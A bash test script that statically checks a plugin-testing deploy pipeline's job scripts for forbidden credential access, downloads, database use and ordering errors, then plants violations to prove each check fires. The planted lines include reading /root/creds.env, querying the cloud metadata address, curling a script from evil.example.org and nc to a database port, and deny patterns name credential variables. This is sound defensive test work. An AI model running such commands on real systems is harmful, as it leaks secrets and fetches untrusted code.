#!/bin/bash
# Static checks of the pc1202 s2 job scripts (ernst RV-CREDS-LATE B2). Offline, no box. A stub proves shape, not behaviour: the
# first real run is the proof. Each rule below is also run against a planted violation and must FAIL there (a check that cannot go red is not one).
#   bash tests/plugins/pc1202-s2/s2-test.sh [dir]
set -u
D=${1:-$(cd "$(dirname "$0")" && pwd)}
fails=0
ok() { echo "  ok   $1"; }
bad() { echo "  FAIL $1" >&2; fails=$((fails + 1)); }
LIBROOT=$(cd "$D/../../.." && pwd)   # the repo root: the real deploy/wfp/lib.sh and deploy/a-settings.sh the build functions must follow
lnof() { grep -n "$2" "$1" | grep -v '^[0-9]*:[[:space:]]*#' | sed -n 1p | cut -d: -f1; }
tokorder() {  # tokorder <file> <function> <a|b|c tokens>: the tokens of the function body in line order, as one line
  awk -v fn="$2" -v toks="$3" 'BEGIN { n = split(toks, t, "|") } $0 ~ "^" fn "\\(\\)" { on = 1 } on { for (i = 1; i <= n; i++) if (index($0, t[i]) && $0 !~ /^[ \t]*#/) printf "%s;", t[i] } on && /^}/ { on = 0 }' "$1"
}
valclass_rules() {  # valclass_rules <job.sh>: RULING VALS-CLASSES (#1649). Every credential value the job adds goes through addval WITH a literal declared class, both ways.
  local j=$1 canary a b m calls c w
  canary=$(python3 -I -c 'import sys; sys.path.insert(0, sys.argv[1]); import pc_lib; print(" ".join(pc_lib.CANARY_CLASSES))' "$LIBROOT/tests/plugins") || { echo "valclasses: could not read pc_lib.CANARY_CLASSES"; return; }
  a=$(sed -n 's/^CLASSES_A="\([^"]*\)"$/\1/p' "$j"); b=$(sed -n 's/^CLASSES_B="\([^"]*\)"$/\1/p' "$j"); m=$(sed -n 's/^MASK_ONLY="\([^"]*\)"$/\1/p' "$j")
  [ -n "$a" ] && [ -n "$b" ] || { echo "valclasses: CLASSES_A and CLASSES_B must be literal, non-empty lists"; return; }
  case "$a$b$m" in *'$'*|*'`'*) echo "valclasses: a class list is computed, not a constant" ;; esac
  for c in $a $b; do case " $canary " in *" $c "*) ;; *) echo "valclasses: the declared class $c is not a pc_lib.CANARY_CLASSES class" ;; esac; done
  for c in $m; do case " $canary " in *" $c "*) echo "valclasses: $c is MASK_ONLY but is a harness class (it would hide a missing one)" ;; esac; done
  [ "$(grep -cE '(>>|tee)[^#]*vals\.extra' "$j")" = 1 ] || echo "valclasses: vals.extra is written outside addval (or addval is gone)"
  grep -qF "  printf '%s\n' \"\$v\" >> \"\$RT/vals.extra\"" "$j" || echo "valclasses: the one vals.extra write is not addval's"
  calls=$(grep -vE '^[[:space:]]*#' "$j" | grep -vE '^(addval|tfadd)\(\)' | grep -oE '(addval [^ ;)]+|tfadd "\$s" [a-z_]+ [a-z-]+)' | sed 's/^addval //; s/^tfadd "\$s" [a-z_]* //')
  [ -n "$calls" ] || echo "valclasses: no addval call at all"
  for w in $calls; do case "$w" in [a-z]*) ;; *) echo "valclasses: an addval call with a class that is not a literal word: $w" ;; esac; done
  for w in $calls; do case " $a $b $m " in *" $w "*) ;; *) echo "valclasses: a value of the class $w is added but no tier declares it" ;; esac; done
  for c in $a $b $m; do case " $(echo $calls) " in *" $c "*) ;; *) echo "valclasses: the class $c is declared but nothing adds a value of it" ;; esac; done
  grep -qF 'PC_VALUE_CLASSES="${CLASSES// /,}" PC_VALUE_CLASS_FILE="$RT/vals.classes"' "$j" || echo "valclasses: the harness is not given the class list and the labelled file"
  grep -q '^CLASSES=\$CLASSES_B; \[ "\$TIER" != a \] || CLASSES=\$CLASSES_A$' "$j" || echo "valclasses: the tier does not pick its fixed list"
  # #1696 M3: the lines (comments aside) that NAME vals.extra or vals.classes are pinned, in order, in vals-lines.pin: a truncate (`: > "$RT/vals.extra"`), a python or other write, a moved or removed
  # reader changes the set and goes red. The limit, stated: a path built in pieces (a variable that is not spelled vals.extra) is not seen by a text rule.
  [ -s "$(dirname "$j")/vals-lines.pin" ] || echo "valclasses: vals-lines.pin is missing or empty"
  grep -vE '^[[:space:]]*#' "$j" | grep -E 'vals\.(extra|classes)' | cmp -s - "$(dirname "$j")/vals-lines.pin" || echo "valclasses: the lines that name vals.extra or vals.classes are not the pinned set (vals-lines.pin)"
}
rules() {  # rules <dir> <label>: prints a line per violated rule
  local d=$1 f
  valclass_rules "$d/pc1202-s2-job.sh"
  # #1855: guard the literal eval and source command forms used by this job.
  # The credential source has its own validation and ordering checks below.
  awk '
    /^trap finalize EXIT$/ { found = 1; exit }
    /^[[:space:]]*#/ { next }
    {
      sub(/^set -a; \. "\$RT\/creds\.env";/, "")
      sub(/^\. tests\/prod-guard\.sh[[:space:]]*$/, "")
      sub(/^tf_out\(\) \{ \( \. deploy\/wfp\/lib\.sh &&/, "")
      if ($0 ~ /(^|[;(&|])[[:space:]]*(eval|source|\.)[[:space:]]/)
        print "job: data-evaluating command before finalize at line " NR
    }
    END { if (!found) print "job: missing finalize EXIT trap" }
  ' "$d/pc1202-s2-job.sh"
  for f in prep untrusted job a-prep; do bash -n "$d/pc1202-s2-$f.sh" 2>/dev/null || echo "syntax: $f"; done
  # the untrusted phase never names a credential, the creds file, a token or the metadata address
  grep -nE 'creds\.env|CLOUDFLARE_API_TOKEN|PC_LOG_TOKEN|MYSQL_PASSWORD|PC_OP_TOKEN|SPIKE_TOKEN|169\.254|sudo|/root' "$d/pc1202-s2-untrusted.sh" | grep -v '^[0-9]*:#' | sed 's/^/untrusted names a credential or root path: /'
  # the prep (no creds) never reads creds.env
  grep -nE 'creds\.env' "$d/pc1202-s2-prep.sh" | grep -v '^[0-9]*:#' | sed 's/^/prep reads the creds: /'
  # the trusted job fetches nothing: no clone, no package manager, no download of code
  grep -nE '(^|[ ;(|&])(git clone|git fetch|apt-get|apt |npm (install|ci)|pip |composer |unzip |wget )' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:#' | sed 's/^/job fetches or installs: /'
  grep -nE 'curl[^|]*https?://[^"$ ]*' "$d/pc1202-s2-job.sh" | grep -vE 'api\.cloudflare\.com|\$O_|\$HOSTA|workers\.dev|\$\{?host' | grep -v '^[0-9]*:#' | sed 's/^/job curls an unexpected host: /'
  # the job never executes anything from pfjob's tree
  grep -nE '(bash|sh|source|\.|python3( -I)?|node|npm) +["$]?(/home/pfjob|\$HOMEJ)' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:#' | sed 's/^/job executes pfjob data: /'
  # the trusted job reads the creds only after the staged builds were checked, and checks links and paths
  grep -q 'holds a link or a special file' "$d/pc1202-s2-job.sh" || echo "job: no link check of the staged build"
  grep -q 'absolute or \.\. path' "$d/pc1202-s2-job.sh" || echo "job: no path check of the staged build"
  # B4 family: no `cmd | grep -q` anywhere in the three scripts (under pipefail the writer dies on the closed pipe and the check reads 141)
  for f in prep untrusted job a-prep; do
    grep -nE '\|[[:space:]]*(e|f)?grep[[:space:]]+(-[A-Za-z]*q|--quiet)' "$d/pc1202-s2-$f.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed "s/^/$f pipes into grep -q: /"
  done
  # the box job has NO database name, credential or port (lead ruling #1649): every database step is in pc1202-s2-a-prep.sh, on the laptop
  grep -niE 'mysql|3306' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job names a database: /'
  grep -nE '_ocversions\?op=(install|remove)' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job installs or removes the versions table: /'
  # kind a has no store import (/_sqlimport answers 409, #1478): the job names it only in comments, and tags every tier A row with the load path
  grep -nE '_sqlimport' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job uses _sqlimport: /'
  grep -q 'tag_rows "\$O/rows-\$slug.jsonl" "\$A_LOAD_PATH"' "$d/pc1202-s2-job.sh" || echo "job: tier A rows are not tagged with the load path"
  grep -q '^SITE_A=pc1202a; SITE_B=pc1202b; ADDED=""' "$d/pc1202-s2-job.sh" || echo "job: pc1202a is in the removal list (the lead removes it at item 7)"
  # placeholders are explicit, and the scripts stop on them
  grep -q "__PF_SHA__" "$d/pc1202-s2-prep.sh" && grep -q "__PF_SHA__" "$d/pc1202-s2-untrusted.sh" || echo "placeholders: PF_SHA"
  grep -q 'set -euo pipefail' "$d/pc1202-s2-prep.sh" && grep -q 'set -euo pipefail' "$d/pc1202-s2-untrusted.sh" && grep -q 'set -euo pipefail' "$d/pc1202-s2-job.sh" || echo "a script lacks set -euo pipefail"
  # the harness runs with a scrubbed environment (no deploy token in the process that talks to plugin pages)
  grep -q 'env -i ' "$d/pc1202-s2-job.sh" || echo "job: the harness is not run under env -i"
  # S2-BATCH withdrawn, remote packs (2026-12-03): the b build runs remote_pack_defaults before build.sh (as deploy/wfp/site add does), the a build
  # a_remote_pack_defaults before its opcache-a.sh; the known-bad fixture goes in BEFORE the packs; the packs are checked after the build; the
  # trusted job builds nothing; and the two build functions keep the order of deploy/wfp/lib.sh and deploy/a-settings.sh.
  local u=$d/pc1202-s2-untrusted.sh r1 b1 a1 ao fb fa rb sr
  r1=$(lnof "$u" '^  remote_pack_defaults$'); b1=$(lnof "$u" '\./build\.sh >')
  { [ -n "$r1" ] && [ -n "$b1" ] && [ "$r1" -lt "$b1" ]; } || echo "untrusted: remote_pack_defaults is not before the b build"
  a1=$(lnof "$u" '^  a_remote_pack_defaults$'); ao=$(lnof "$u" '\./opcache-a\.sh >')
  { [ -n "$a1" ] && [ -n "$ao" ] && [ "$a1" -lt "$ao" ]; } || echo "untrusted: a_remote_pack_defaults is not before the a build"
  [ "$(grep -c 'add_fixture "\$site" || exit \$?' "$u")" = 2 ] || echo "untrusted: add_fixture is not called once per tier"
  fb=$(grep -n 'add_fixture "\$site" || exit \$?' "$u" | sed -n 1p | cut -d: -f1); fa=$(grep -n 'add_fixture "\$site" || exit \$?' "$u" | sed -n 2p | cut -d: -f1)
  rb=$(lnof "$u" 'remote_pack_build "\$woo"'); sr=$(lnof "$u" 'site-remote\.py build/site\.zip')
  { [ -n "$fb" ] && [ -n "$rb" ] && [ "$fb" -lt "$rb" ]; } || echo "untrusted: the b fixture is not added before the packs"
  { [ -n "$fa" ] && [ -n "$sr" ] && [ "$fa" -lt "$sr" ]; } || echo "untrusted: the a fixture is not added before the packs"
  grep -q 'packs_check "\$APP" "\$id"' "$u" || echo "untrusted: the packs are not checked after the build"
  # pc1202s2c: build/ holds an upstream symlink (build/cache); the tarball is made only after deref_links, and the trusted job still refuses every link
  [ "$(grep -c '^  deref_links "\$APP/build" || exit \$?$' "$u")" = 1 ] || echo "untrusted: deref_links is not called once before the tarball"
  rb=$(lnof "$u" '^  deref_links "\$APP/build"'); sr=$(lnof "$u" 'tar -C "\$APP" --exclude=build/cache -czf')
  { [ -n "$rb" ] && [ -n "$sr" ] && [ "$rb" -lt "$sr" ]; } || echo "untrusted: deref_links does not run before the tarball"
  grep -nE '(^|[ ;(])(build_dosql|build_a|a_build_primed|\./build\.sh|\./opcache(-a)?\.sh|BUILD=1)' "$d/pc1202-s2-job.sh" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/job builds: /'
  grep -q 'BUILD=0' "$d/pc1202-s2-job.sh" || echo "job: no BUILD=0 deploy"
  # B6: the staged id goes to the harness as PC_BUILD_ID on BOTH tiers (one run_harness), the job stops without one, and stage checks the id form
  grep -q 'PC_BUILD_ID="\$bid"' "$d/pc1202-s2-job.sh" || echo "job: the harness is not given the staged build id (PC_BUILD_ID)"
  grep -q 'bid=\$(staged_id "\$slug") ||' "$d/pc1202-s2-job.sh" || echo "job: run_harness does not stop without a staged build id"
  grep -q 'id_form_ok "\$(read_id "\$1")" ||' "$d/pc1202-s2-job.sh" || echo "job: stage does not check the build id form"
  [ "$(grep -cE '^  hx=0; run_harness "\$slug" \|\| hx=\$\?$' "$d/pc1202-s2-job.sh")" = 1 ] || echo "job: run_harness is not called once per plugin"
  # S2-ONE: one box per tier, one bundle per plugin (base + the plugin + the fixture), the fixture is the control, WooCommerce is the active base
  grep -q 'PC_BUILD_ID="\$bid"' "$d/pc1202-s2-job.sh" && grep -q -- '--only "\$slug" --controls pc-known-bad --base-active woocommerce' "$d/pc1202-s2-job.sh" || echo "job: the harness is not run for ONE plugin with the fixture as its control"
  grep -q '^TIER=\$(cat /root/tier 2> /dev/null)' "$d/pc1202-s2-job.sh" && grep -q 'printf %s "\$TIER" > /root/tier; chmod 600' "$d/pc1202-s2-prep.sh" || echo "tier: the job does not read the root-owned /root/tier that the prep writes"
  grep -q '^TIER=__TIER__' "$d/pc1202-s2-prep.sh" && grep -q '^TIER=__TIER__' "$d/pc1202-s2-untrusted.sh" && grep -q '^BATCH=__BATCH__' "$d/pc1202-s2-untrusted.sh" || echo "placeholders: TIER and BATCH"
  grep -q 'le 20 \] || { echo "the batch' "$u" || echo "untrusted: the batch is not bounded to 20 plugins"
  # #1820: tier a is on PlanetScale. What the site is comes from inputs, so no earlier host's name is in the job or the kind a prep, and the prep has the three input placeholders
  grep -qiE 'azure|wpref' "$d/pc1202-s2-job.sh" "$d/pc1202-s2-a-prep.sh" && echo "kind a: the job or the prep names azure or wpref (the placement and the host come from inputs, #1820)"
  grep -q '^A_PLACEMENT=__A_PLACEMENT__' "$d/pc1202-s2-prep.sh" && grep -q "^A_HOST_LABEL='__A_HOST_LABEL__'" "$d/pc1202-s2-prep.sh" && grep -q '^A_OCV=__A_OCV__' "$d/pc1202-s2-prep.sh" || echo "placeholders: A_PLACEMENT, A_HOST_LABEL and A_OCV"
  grep -q 'deploy_edge_unmeasured_ok "\$O/deploy-\$slug.log"; then' "$d/pc1202-s2-job.sh" || echo "job: a failed post-install check of only the guest page-cache reads is not read as an edge-unmeasured condition (pagefeather#1857)"
  grep -q 'export KIND=a PLACEMENT="\$A_PLACEMENT"' "$d/pc1202-s2-job.sh" || echo "kind a: the placement of a site call is not the input A_PLACEMENT"
  grep -q 'build_one "\$TIER" "pc1202\$TIER" "\$slug"' "$u" || echo "untrusted: one bundle per plugin is not built"
  grep -q 'WOO_ACTIVE=1 BUILD=0 ALLOW_PLAIN_BUILD=1' "$d/pc1202-s2-job.sh" || echo "job: no ALLOW_PLAIN_BUILD=1 (the second update of a site is refused without it)"
  grep -q 'deploy_failed_ok "\$O/deploy-\$slug.log" ||' "$d/pc1202-s2-job.sh" || echo "job: a failed deploy is not checked for a clean rollback before the job goes on"
  # RV7-ONE: S1 repeated build id, S2 rows counted, B1 the site read back after a rollback, the ALLOW_PLAIN_BUILD guard (the functions themselves are in s2-behaviour-test.sh)
  grep -q 'ids_ok "\$HOMEJ/build-ids.txt" "\$TIER" ||' "$d/pc1202-s2-job.sh" || echo "job: build-ids.txt is not checked for a repeated build id (S1)"
  grep -q 'rows_ok "\$O/rows-\$SITE.jsonl" \$SLUGS ||' "$d/pc1202-s2-job.sh" || echo "job: the rows are not counted at the end (S2)"
  grep -q 'rolled_back_ok "\$PRE_ID" ||' "$d/pc1202-s2-job.sh" || echo "job: the site is not read back after a rollback (B1)"
  grep -q 'plain_guard "\$SITE" "\$BUILD" || exit 43' "$d/pc1202-s2-job.sh" || echo "job: ALLOW_PLAIN_BUILD is not guarded to BUILD=0 on the two throwaways"
  sed -n '/^deploy_one() {/,/pg_guard_wfp/p' "$d/pc1202-s2-job.sh" | grep -Fq 'PC_ROOT="$PFD" PC_FIXTURE=1 SITE="$SITE" tests/plugins/pc-fixture.sh --check-build "$TIER" "$BUILD_ID" "$APP/build" || exit 43' || echo "job: missing staged fixture check"
  grep -q 'stage "\$slug" || exit \$?' "$d/pc1202-s2-job.sh" || echo "job: deploy_one does not stop when stage fails (B3)"
  grep -q 'http_allow_ok "\$(cat "\$O/http-allow-hosts-\$s.txt")" "\$hdef" ||' "$d/pc1202-s2-job.sh" || echo "job: HTTP_ALLOW_HOSTS is not checked by http_allow_ok"
  grep -q 'live build id before this box' "$d/pc1202-s2-job.sh" || echo "job: the live id before the first deploy is not recorded in conditions (C1 read)"
  grep -q 'FAILED on its first add' "$d/pc1202-s2-job.sh" || echo "job: a failed first add (tier b) does not stop the job"
  grep -q 'build-\$TIER-\$slug.tgz' "$d/pc1202-s2-job.sh" || echo "job: one tarball per plugin is not read"
  grep -q 'pc_deploy_row.py' "$d/pc1202-s2-job.sh" || echo "job: a failed deploy has no row"
  local j=$d/pc1202-s2-job.sh bg bw ck cs
  # #1696 M2: the key names of creds.env are checked, before the file is sourced, against the fixed set of the tier (the function itself is run in s2-behaviour-test.sh)
  ck=$(lnof "$j" '^ckmsg=\$(creds_keys_ok "\$RT/creds.env" "\$TIER") || { log "CHECK: \$ckmsg: STOP"; .*exit 19; }$'); cs=$(lnof "$j" '^set -a; \. "\$RT/creds.env"; set +a$')
  { [ -n "$ck" ] && [ -n "$cs" ] && [ "$ck" -lt "$cs" ]; } || echo "creds: the key names are not checked before creds.env is read"
  grep -E '^ckmsg=.*exit 19; }$' "$j" | grep -qF '> "$OUT/STOP.txt"' || echo "creds: exit 19 does not write its reason to STOP.txt"
  [ "$(grep -cE '^[^#]*(\.|source) +"?\$RT/creds\.env' "$j")" = 1 ] || echo "creds: creds.env is not read in exactly one place"
  grep -qF 'want="CLOUDFLARE_API_TOKEN CLOUDFLARE_ACCOUNT_ID PC_LOG_TOKEN"; [ "$t" != a ] || want="$want PC_ADMIN_PASSWORD_A A_PREP_AT"' "$j" || echo "creds: the fixed key set of the tier is not the ruled one"
  # #1696 M1 and M8: a failed read of a secret of the owned site stops the ship; the five are also read right after the tier's first good deploy
  grep -qF 'tfadd() { local v; v=$(tf_out "$1" "$2" 2>/dev/null) && [ -n "$v" ] || return 1; addval "$3" "$v"; }' "$j" || echo "mask: tfadd does not fail on a failed or empty read"
  grep -qF 'tf_final() { tf_secrets "$1" || [ "$1" != "$SITE" ]; }' "$j" || echo "mask: tf_final does not stop on the owned site"
  grep -qF 'for s in $SITE_A $ADDED; do tf_final "$s" || { log "CHECK: the terraform secrets of $s cannot all be read: STOP"; stop=' "$j" || echo "mask: finalize does not stop when the terraform secrets of the owned site cannot be read"
  grep -qF '[ "$STORE_DONE" = 1 ] || { tf_secrets "$SITE" || { log "CHECK: the five terraform secrets of $SITE cannot all be read after its first good deploy: STOP"; exit 49; }; store_check; }' "$j" || echo "mask: the five secrets are not read after the first good deploy"
  # #1696 M4: the limit on the box-minted temporary R2 credentials is stated in the job header and in conditions.txt
  grep -qF '#1696 M4 (the LIMIT' "$j" && grep -qF 'echo "limit (#1696 M4): the temporary R2 credentials minted on this box' "$j" || echo "limit: the temporary R2 credential limit is not stated in the header and in conditions.txt"
  # #1670 M1: BUILD=0 names the staged build it deploys
  grep -qF 'BUILD_ID=$(staged_id "$slug") || exit 72; export BUILD_ID' "$j" || echo "job: BUILD=0 is not given the staged build id (BUILD_ID)"
  # RV11 N11, N12: the wait is 75 s by default, taken as an argument (no environment knob), and its clock starts AFTER the removal read back gone
  grep -qF 'local l=$O/remove-brick-$1.log cool=${2:-75} rm_done' "$j" || echo "brick: the wait is not 75 s by default, or rm_done is not local"
  grep -n 'RB_COOLDOWN' "$j" | grep -v '^[0-9]*:[[:space:]]*#' | sed 's/^/brick: an environment knob for the wait: /'
  bg=$(lnof "$j" "grep -q 'every part is gone'"); bw=$(lnof "$j" '^  rm_done=\$(date +%s); while \[ \$(( \$(date +%s) - rm_done )) -lt "\$cool" \]')
  { [ -n "$bg" ] && [ -n "$bw" ] && [ "$bg" -lt "$bw" ]; } || echo "brick: the wait does not start after the removal read back every part gone"
  # RULING BRICK (#1649): exit 4 on tier a stops the tier; on tier b the bricked site is masked, removed, read back gone and replaced (a fresh add, the store reloaded); never reused
  local j=$d/pc1202-s2-job.sh bm bs
  grep -qF 'if [ "$hx" = 4 ] && [ "$TIER" = a ]; then log "tier a: $slug left the site broken (exit 4): its row is kept and the tier STOPS (the store cannot be reloaded from the box)"; exit 4; fi' "$j" || echo "brick: exit 4 on tier a does not stop the tier"
  grep -qF '  ADDED=${ADDED% $SITE}; B_ADDED=0; STORE_DONE=0' "$j" || echo "brick: the replacement does not reset B_ADDED and STORE_DONE (a bricked site would be reused)"
  grep -qF "grep -q 'every part is gone' \"\$l\" ||" "$j" || echo "brick: the removal is not read back as every part gone"
  grep -qF 'brick_replace_b "$slug" || exit $?' "$j" || echo "brick: exit 4 on tier b does not replace the site"
  bm=$(lnof "$j" '    brick_mask || '); bs=$(lnof "$j" '    brick_replace_b "\$slug"')
  { [ -n "$bm" ] && [ -n "$bs" ] && [ "$bm" -lt "$bs" ]; } || echo "brick: the secrets are not read before the site is removed"
  { [ "$(grep -cF '|| return 1; [ -n "$v" ] || return 1; addval' "$j")" = 5 ] && [ "$(grep -cF 'v=$(tf_out "$s" ' "$j")" = 5 ]; } || echo "brick: an empty secret read is not a stop (each of the five outputs is read once, checked, and that value added)"
  # the "absent only" sweep: each absence is read from a reply shown to be real; the job never claims "no mail binding" (every site carries EMAIL send_email); links in a fixed order
  grep -q 'fetch_absent_ok "\$O/deploy-\$slug.log" ||' "$d/pc1202-s2-job.sh" || echo "job: the deploy log is not checked with fetch_absent_ok"
  grep -q 'forbidden_ok "\$O/bindings-\$s.json" ||' "$d/pc1202-s2-job.sh" || echo "job: check_bindings does not use forbidden_ok"
  grep -q 'bindings_read_ok "\$B" ||' "$d/pc1202-s2-job.sh" || echo "job: check_bindings does not prove the bindings reply is real"
  grep -q 'http_allow_read "\$B" >' "$d/pc1202-s2-job.sh" || echo "job: HTTP_ALLOW_HOSTS is not read with http_allow_read"
  grep -q 'mail_from_absent "\$B" ||' "$d/pc1202-s2-job.sh" || echo "job: MAIL_FROM is not checked with mail_from_absent"
  grep -n 'no mail' "$d/pc1202-s2-job.sh" | sed 's/^/job claims no mail binding: /'
  grep -q 'done < <(find "\$d" -type l -print0 | LC_ALL=C sort -z)' "$u" || echo "untrusted: deref_links does not take the links in a fixed order"
  if [ -f "$LIBROOT/deploy/wfp/lib.sh" ] && [ -f "$LIBROOT/deploy/a-settings.sh" ]; then
    [ -n "$(tokorder "$LIBROOT/deploy/wfp/lib.sh" build_dosql './prepare.sh|./build.sh >|./opcache.sh >|remote_pack_build "')" ] && [ -n "$(tokorder "$LIBROOT/deploy/a-settings.sh" a_build_primed './opcache-a.sh|a_opcache_count|opcache-remote.py|site-remote.py')" ] || echo "drift: the real functions were not found (a comparison of two empty lists proves nothing)"
    [ "$(tokorder "$LIBROOT/deploy/wfp/lib.sh" build_dosql './prepare.sh|./build.sh >|./opcache.sh >|remote_pack_build "')" = "$(tokorder "$u" build_b './prepare.sh|./build.sh >|./opcache.sh >|remote_pack_build "')" ] || echo "drift: build_b does not keep the order of build_dosql"
    [ "$(tokorder "$LIBROOT/deploy/a-settings.sh" a_build_primed './opcache-a.sh|a_opcache_count|opcache-remote.py|site-remote.py')" = "$(tokorder "$u" build_a_pc './opcache-a.sh|a_opcache_count|opcache-remote.py|site-remote.py')" ] || echo "drift: build_a_pc does not keep the order of a_build_primed"
  fi
}
out=$(rules "$D"); [ -z "$out" ] && ok "the s2 job scripts satisfy every rule" || { bad "violations: $out"; }
# planted violations: each must be reported
T=$(mktemp -d); trap 'rm -rf "$T"' EXIT
plant() {  # plant <file> <sed script> <expected text>
  rm -rf "$T/c"; cp -R "$D" "$T/c"; sed -i.bak "$2" "$T/c/$1"; rm -f "$T/c/$1.bak"
  if [ "$(cmp -s "$D/$1" "$T/c/$1" && echo same)" = same ]; then bad "planted edit did not load: $3"; return; fi
  local seen; seen=$(rules "$T/c"); case "$seen" in *"$3"*) ok "planted violation is caught: $3";; *) bad "planted violation NOT caught: $3";; esac
}
plant pc1202-s2-untrusted.sh '$a\
cat /root/creds.env' "untrusted names a credential"
plant pc1202-s2-untrusted.sh '$a\
curl -q -s http://169.254.169.254/' "untrusted names a credential"
plant pc1202-s2-prep.sh '$a\
. /root/creds.env' "prep reads the creds"
plant pc1202-s2-job.sh '$a\
git clone https://example.org/x.git /tmp/x' "job fetches or installs"
plant pc1202-s2-job.sh '$a\
npm install left-pad' "job fetches or installs"
plant pc1202-s2-job.sh '$a\
curl -q -fsS https://evil.example.org/x.sh' "job curls an unexpected host"
plant pc1202-s2-job.sh '$a\
bash /home/pfjob/work/x.sh' "job executes pfjob data"
plant pc1202-s2-job.sh '/pc-fixture.sh --check-build/d' "job: missing staged fixture check"
plant pc1202-s2-job.sh 's/holds a link or a special file/holds nothing/' "no link check"
plant pc1202-s2-job.sh 's/env -i /env /' "not run under env -i"
plant pc1202-s2-untrusted.sh '/^  deref_links "$APP\/build" || exit $?$/d' "deref_links is not called once"
plant pc1202-s2-untrusted.sh 's|^  deref_links "$APP/build" \|\| exit $?$|  : x|;s|^  tar -C "$APP" --exclude=build/cache -czf|  deref_links "$APP/build" \|\| exit $?; tar -C "$APP" --exclude=build/cache -czf|' "deref_links does not run before the tarball"
plant pc1202-s2-job.sh '$a\
ls /tmp | grep -q x' "job pipes into grep -q"
plant pc1202-s2-untrusted.sh '$a\
ls /tmp | grep -qv x' "untrusted pipes into grep -q"
plant pc1202-s2-prep.sh '$a\
ls /tmp | grep -q x' "prep pipes into grep -q"
plant pc1202-s2-job.sh '$a\
curl -q -s "$x/_sqlimport?counts=1"' "job uses _sqlimport"
plant pc1202-s2-job.sh '$a\
echo "$MYSQL_HOST"' "job names a database"
plant pc1202-s2-job.sh '$a\
mysql -e x' "job names a database"
plant pc1202-s2-job.sh '$a\
nc db.example.org 3306' "job names a database"
plant pc1202-s2-job.sh '$a\
curl -q -X POST "$u/_ocversions?op=install"' "job installs or removes"
plant pc1202-s2-a-prep.sh '$a\
ls | grep -q x' "a-prep pipes into grep -q"
plant pc1202-s2-job.sh 's/tag_rows "\$O/tag_rowz "\$O/' "tier A rows are not tagged"
plant pc1202-s2-job.sh 's/ADDED=""/ADDED="$SITE_A"/' "pc1202a is in the removal list"
plant pc1202-s2-prep.sh 's/set -euo pipefail/set -u/' "lacks set -euo pipefail"
plant pc1202-s2-untrusted.sh '/^  remote_pack_defaults$/d' "remote_pack_defaults is not before the b build"
plant pc1202-s2-untrusted.sh '/^  a_remote_pack_defaults$/d' "a_remote_pack_defaults is not before the a build"
plant pc1202-s2-untrusted.sh 's|^    blog=$(mktemp); |    : remote_pack_build "$woo"; blog=$(mktemp); |' "the b fixture is not added before the packs"
plant pc1202-s2-untrusted.sh 's/^    add_fixture "$site" || exit $?$/    : fixture/' "add_fixture is not called once per tier"
plant pc1202-s2-untrusted.sh 's/packs_check "$APP" "$id"/true "$APP" "$id"/' "the packs are not checked after the build"
plant pc1202-s2-untrusted.sh 's|\./prepare\.sh \|\| { echo "prepare.sh failed: the loader was not rebuilt"; exit 1; }$|: noprep|' "drift: build_b does not keep the order"
plant pc1202-s2-job.sh '$a\
BUILD=1 deploy/wfp/site add x' "job builds"
plant pc1202-s2-job.sh '$a\
build_dosql' "job builds"
plant pc1202-s2-job.sh 's/BUILD=0/BUILD=2/g' "job: no BUILD=0 deploy"
plant pc1202-s2-job.sh 's/ PC_BUILD_ID="$bid"//' "the harness is not given the staged build id"
plant pc1202-s2-job.sh 's/bid=$(staged_id "$slug") ||/bid=$(staged_id "$slug"); :/' "run_harness does not stop without a staged build id"
plant pc1202-s2-job.sh 's/id_form_ok "$(read_id "$1")" ||/true ||/' "stage does not check the build id form"
plant pc1202-s2-job.sh 's/^  hx=0; run_harness "$slug" || hx=$?$/  hx=0; : run_harness "$slug"/' "run_harness is not called once per plugin"
plant pc1202-s2-job.sh 's/ --controls pc-known-bad / /' "the harness is not run for ONE plugin"
plant pc1202-s2-job.sh 's/--base-active woocommerce/--base-active none/' "the harness is not run for ONE plugin"
plant pc1202-s2-job.sh 's|^TIER=$(cat /root/tier|TIER=$(cat /root/tierx|' "the job does not read the root-owned /root/tier"
plant pc1202-s2-prep.sh 's|printf %s "$TIER" > /root/tier|printf %s "$TIER" > /root/tierx|' "the job does not read the root-owned /root/tier"
plant pc1202-s2-job.sh 's/deploy_edge_unmeasured_ok "$O\/deploy-$slug.log"; then/deploy_edge_unmeasured_ok_x "$O\/deploy-$slug.log"; then/' "a failed post-install check of only the guest page-cache reads is not read as an edge-unmeasured condition"
plant pc1202-s2-untrusted.sh 's/^BATCH=__BATCH__/BATCH=1-20/' "placeholders: TIER and BATCH"
plant pc1202-s2-prep.sh 's/^TIER=__TIER__/TIER=a/' "placeholders: TIER and BATCH"
plant pc1202-s2-untrusted.sh 's/ -le 20 \] || { echo "the batch/ -le 99 ] || { echo "the batch/' "the batch is not bounded to 20"
plant pc1202-s2-untrusted.sh 's/^  build_one "$TIER" "pc1202$TIER" "$slug"$/  : build_one/' "one bundle per plugin is not built"
plant pc1202-s2-job.sh 's/ ALLOW_PLAIN_BUILD=1//' "no ALLOW_PLAIN_BUILD=1"
plant pc1202-s2-job.sh 's/deploy_failed_ok "$O\/deploy-$slug.log" ||/deploy_failed_ok "$O\/deploy-$slug.log"; :/' "a failed deploy is not checked for a clean rollback"
plant pc1202-s2-job.sh 's/ids_ok "\$HOMEJ/ids_okk "$HOMEJ/' "build-ids.txt is not checked for a repeated build id"
plant pc1202-s2-job.sh 's/rows_ok "\$O/rows_okk "$O/' "the rows are not counted at the end"
plant pc1202-s2-job.sh 's/rolled_back_ok "\$PRE_ID" ||/rolled_back_ok "$PRE_ID"; :/' "the site is not read back after a rollback"
plant pc1202-s2-job.sh 's/plain_guard "\$SITE" "\$BUILD" || exit 43/:/' "ALLOW_PLAIN_BUILD is not guarded"
plant pc1202-s2-job.sh 's/stage "\$slug" || exit \$?/stage "$slug"/' "deploy_one does not stop when stage fails"
plant pc1202-s2-job.sh 's/http_allow_ok "\$(cat/http_allow_okk "$(cat/' "HTTP_ALLOW_HOSTS is not checked by http_allow_ok"
